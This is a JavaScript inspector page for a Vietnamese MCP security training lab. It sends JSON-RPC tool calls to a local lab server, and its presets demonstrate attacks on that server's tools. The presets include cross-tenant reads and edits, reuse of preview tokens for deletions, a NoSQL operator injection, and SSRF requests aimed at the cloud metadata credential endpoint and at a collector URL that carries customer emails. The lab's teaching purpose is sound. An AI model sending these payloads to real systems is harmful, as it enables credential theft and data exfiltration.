// MCP Inspector (bài 49–58, 60, 62, 64). Script ngoài để chạy được dưới CSP nonce.
(function () {
  const $ = (id) => document.getElementById(id);
  const esc = (s) => String(s ?? "").replace(/[&<>"']/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" })[c]);
  let rpcId = 0;
  let lastPreview = "";
  const PRESETS = [
    { g: "Demo 1 (54/60)", label: "1. Anna list_campaigns", token: "mcp_anna_alpha", tool: "list_campaigns", args: {} },
    { g: "Demo 1 (54/60)", label: "2. Anna get_campaign 201 (của Beta)", token: "mcp_anna_alpha", tool: "get_campaign", args: { id: 201 } },
    { g: "Demo 1 (54/60)", label: "3. Anna list_campaigns shop=beta", token: "mcp_anna_alpha", tool: "list_campaigns", args: { shop: "beta" } },
    { g: "Demo 1 (54/60)", label: "4. Anna update_draft 201", token: "mcp_anna_alpha", tool: "update_draft", args: { id: 201, subject: "Hacked by Alpha" } },
    { g: "Demo 1 (54/60)", label: "4b. Anna create_draft vào shop beta", token: "mcp_anna_alpha", tool: "create_draft", args: { name: "Draft lạ", subject: "Từ Alpha", body: "x", shop: "beta" } },
    { g: "Demo 1 (54/60)", label: "5. Ben list_campaigns (đối chứng)", token: "mcp_ben_beta", tool: "list_campaigns", args: {} },
    { g: "Demo 2 (56)", label: "1. Preview xóa A=101", token: "mcp_anna_alpha", tool: "delete_campaign_preview", args: { id: 101 } },
    { g: "Demo 2 (56)", label: "2. Execute token của A nhưng id=B 102", token: "mcp_anna_alpha", tool: "delete_campaign_execute", args: { preview_token: "$PV", id: 102 } },
    { g: "Demo 2 (56)", label: "3. Execute đúng A=101 (bấm 2 lần)", token: "mcp_anna_alpha", tool: "delete_campaign_execute", args: { preview_token: "$PV", id: 101 } },
    { g: "Demo 2 (56)", label: "4. Execute không có token", token: "mcp_anna_alpha", tool: "delete_campaign_execute", args: { id: 101 } },
    { g: "49/52", label: "49. send_campaign 101", token: "mcp_anna_alpha", tool: "send_campaign", args: { id: 101 } },
    { g: "49/52", label: "52. Sam (staff) list_customers", token: "mcp_sam_alpha", tool: "list_customers", args: {} },
    { g: "53", label: "53. subject là object", token: "mcp_anna_alpha", tool: "create_draft", args: { name: "x", subject: { $gt: "" }, body: "y" } },
    { g: "53", label: "53. send_at rác + id âm", token: "mcp_anna_alpha", tool: "create_draft", args: { name: "x", subject: "y", body: "z", send_at: "-1 hôm qua" } },
    { g: "55", label: "55. call_partner_api (xem header ở Collector)", token: "api_anna_assistant", tool: "call_partner_api", args: { path: "orders/sync" } },
    { g: "58", label: "58. fetch_url endpoint nội bộ", token: "mcp_anna_alpha", tool: "fetch_url", args: { url: location.origin + "/internal/config" } },
    { g: "58", label: "58. fetch_url metadata cloud", token: "mcp_anna_alpha", tool: "fetch_url", args: { url: "http://169.254.169.254/latest/meta-data/iam/security-credentials/" } },
    { g: "58", label: "58. fetch_url collector kèm dữ liệu", token: "mcp_anna_alpha", tool: "fetch_url", args: { url: location.origin + "/collector/x?data=linh.nguyen@example.test,minh.tran@example.test" } },
    { g: "58", label: "58. fetch_url domain hợp lệ", token: "mcp_anna_alpha", tool: "fetch_url", args: { url: "https://shopify.dev/docs/apps" } },
    { g: "60", label: "60. Anna remember", token: "mcp_anna_alpha", tool: "remember", args: { note: "Ngân sách quảng cáo tháng 12: 50 triệu" } },
    { g: "60", label: "60. Ben recall", token: "mcp_ben_beta", tool: "recall", args: {} },
    { g: "62", label: "62. create_draft + timeout (bấm 2 lần)", token: "mcp_anna_alpha", tool: "create_draft", args: { name: "Retry test", subject: "s", body: "b" }, meta: { session_id: "phien-1", simulate_timeout: true, idempotency_key: "idem-demo-1" } },
    { g: "62", label: "62. retry cùng idempotency_key", token: "mcp_anna_alpha", tool: "create_draft", args: { name: "Retry test", subject: "s", body: "b" }, meta: { session_id: "phien-1", idempotency_key: "idem-demo-1" } },
  ];

  async function loadAccounts() {
    const r = await fetch("/lab/api/accounts").then((x) => x.json());
    $("tokenSel").innerHTML = r.mcp_tokens.map((t) => `<option value="${esc(t.token)}">${esc(t.label)} [aud=${esc(t.aud)}]</option>`).join("");
    $("token").value = $("tokenSel").value;
    const groups = {};
    PRESETS.forEach((p, i) => { (groups[p.g] ||= []).push(`<option value="${i}">${esc(p.label)}</option>`); });
    $("preset").innerHTML = '<option value="">— chọn —</option>' + Object.entries(groups).map(([g, o]) => `<optgroup label="${esc(g)}">${o.join("")}</optgroup>`).join("");
  }
  function meta() { try { return JSON.parse($("meta").value || "{}"); } catch { alert("_meta không phải JSON"); throw new Error("meta"); } }

  async function rpc(method, params) {
    const body = { jsonrpc: "2.0", id: ++rpcId, method, ...(params ? { params } : {}) };
    const headers = { "Content-Type": "application/json" };
    const server = $("server").value;
    if (server === "/mcp" && $("token").value) headers.Authorization = "Bearer " + $("token").value;
    $("req").textContent = `POST ${server}\n${Object.entries(headers).map(([k, v]) => k + ": " + v).join("\n")}\n\n${JSON.stringify(body, null, 2)}`;
    const res = await fetch(server, { method: "POST", headers, body: JSON.stringify(body) });
    const text = await res.text();
    let json = null; try { json = JSON.parse(text); } catch { /* raw */ }
    $("resp").textContent = `HTTP ${res.status}\n\n${json ? JSON.stringify(json, null, 2) : text}`;
    $("status").textContent = json?.error ? `lỗi ${json.error.code}` : `HTTP ${res.status}`;
    $("status").className = "pill " + (json?.error || res.status >= 400 ? "bad" : "ok");
    const pv = json?.result?.structuredContent?.preview_token;
    if (pv) lastPreview = pv;
    loadState();
    return json;
  }
  async function listTools() {
    const j = await rpc("tools/list", {});
    const tools = j?.result?.tools || [];
    $("tool").innerHTML = tools.map((t) => `<option>${esc(t.name)}</option>`).join("");
    $("tools").innerHTML = tools.length ? `<table class="tbl"><tr><th>Tool</th><th>Mô tả (nguyên văn – model đọc toàn bộ)</th></tr>${tools.map((t) =>
      `<tr><td class="mono">${esc(t.name)}</td><td><pre style="margin:0">${esc(t.description)}</pre></td></tr>`).join("")}</table><p class="muted">${tools.length} tool được cấp cho kết nối này.</p>` : "";
  }
  async function loadState() {
    const s = await fetch("/mcp/api/state").then((x) => x.json());
    $("state").innerHTML = `<div class="grid2"><div><table class="tbl"><tr><th>id</th><th>shop</th><th>name</th><th>subject</th><th>status</th><th>send_at</th></tr>${s.campaigns.map((c) =>
      `<tr><td>${c.id}</td><td>${esc(c.shop_id)}</td><td>${esc(c.name)}</td><td>${esc(String(c.subject).slice(0, 40))}</td><td><span class="pill ${c.status === "deleted" || c.status === "sent" ? "bad" : ""}">${esc(c.status)}</span></td><td class="mono">${esc(c.send_at ?? "")}</td></tr>`).join("")}</table>
      <p class="muted">Outbox: ${s.outbox_count} email</p></div>
      <div><table class="tbl"><tr><th>preview token</th><th>campaign</th><th>used</th><th>hết hạn?</th></tr>${s.preview_tokens.map((t) =>
      `<tr><td class="mono">${esc(t.token)}</td><td>${t.campaign_id}</td><td>${t.used}</td><td>${t.expired ? '<span class="pill bad">đã hết hạn</span>' : "còn hạn"}</td></tr>`).join("")}</table></div></div>`;
  }

  $("tokenSel").addEventListener("change", () => { $("token").value = $("tokenSel").value; });
  $("btnInit").addEventListener("click", () => rpc("initialize", { protocolVersion: "2025-06-18", clientInfo: { name: "shoplab-inspector", version: "1.0" }, capabilities: {} }));
  $("btnList").addEventListener("click", listTools);
  $("tool").addEventListener("change", () => { $("args").value = "{}"; });
  $("btnCall").addEventListener("click", () => {
    let args;
    try { args = JSON.parse($("args").value || "{}"); } catch (e) { alert("arguments không phải JSON: " + e.message); return; }
    rpc("tools/call", { name: $("tool").value, arguments: args, _meta: meta() });
  });
  $("preset").addEventListener("change", async () => {
    const p = PRESETS[$("preset").value];
    if (!p) return;
    $("server").value = "/mcp";
    $("token").value = p.token; $("tokenSel").value = p.token;
    $("meta").value = JSON.stringify(p.meta || { session_id: "phien-1" });
    if (![...$("tool").options].some((o) => o.value === p.tool)) $("tool").innerHTML += `<option>${esc(p.tool)}</option>`;
    $("tool").value = p.tool;
    $("args").value = JSON.stringify(p.args, null, 2).replace('"$PV"', JSON.stringify(lastPreview || "pv_chua_preview"));
  });
  $("btnState").addEventListener("click", loadState);
  $("btnRestore").addEventListener("click", async () => { await fetch("/mcp/api/restore", { method: "POST" }); loadState(); });
  $("btnExpire").addEventListener("click", async () => {
    const r = await fetch("/mcp/api/expire-preview", { method: "POST", headers: { "Content-Type": "application/json" }, body: "{}" }).then((x) => x.json());
    alert(r.note || r.error); loadState();
  });
  loadAccounts().then(loadState);
})();
